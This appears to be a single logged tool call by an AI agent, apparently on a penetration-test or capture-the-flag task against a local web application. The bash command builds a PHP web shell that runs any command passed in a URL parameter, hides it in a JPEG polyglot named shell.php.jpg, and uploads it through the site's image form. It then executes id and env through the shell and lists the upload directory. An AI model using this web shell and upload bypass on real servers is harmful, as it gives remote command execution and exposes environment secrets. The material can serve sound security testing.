# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/xb || exit 1\nprintf '\u003c?php echo \"X_OK\\n\"; system($_GET[\"c\"]); ?\u003e' \u003e payload.txt\ncat base.jpg payload.txt \u003e shell.php.jpg\nls -l shell.php.jpg; file shell.php.jpg\nU=http://127.0.0.1:32975\nprintf '\\n===== UPLOAD polyglot shell.php.jpg =====\\n'\ncurl -s -m 15 -F 'userfile=@shell.php.jpg;type=image/jpeg' -F 'submit=Upload Image' $U/index.php | tr -d '\\r' | grep -E \"href=|Invalid|valid\"\nprintf '\\n===== EXEC test: c=id =====\\n'\ncurl -s -i -m 15 \"$U/upload/shell.php.jpg?c=id\" | head -25\nprintf '\\n===== EXEC test: c=env =====\\n'\ncurl -s -m 15 \"$U/upload/shell.php.jpg?c=env\" | head -60\nprintf '\\n===== dir listing /upload/ =====\\n'\ncurl -s -o /dev/null -w 'upload_dir_status=%{http_code}\\n' \"$U/upload/\"\ncurl -s -m 10 \"$U/upload/\" | head -30\nprintf '\\n===== END =====\\n'","directly_call_reason":"上传 JPEG+PHP 多扩展名多语言文件并验证是否被 Apache 当作 PHP 执行","identifier":"polyglot_upload_exec_test","timeout":80},"identifier":"polyglot_upload_exec_test"}
```

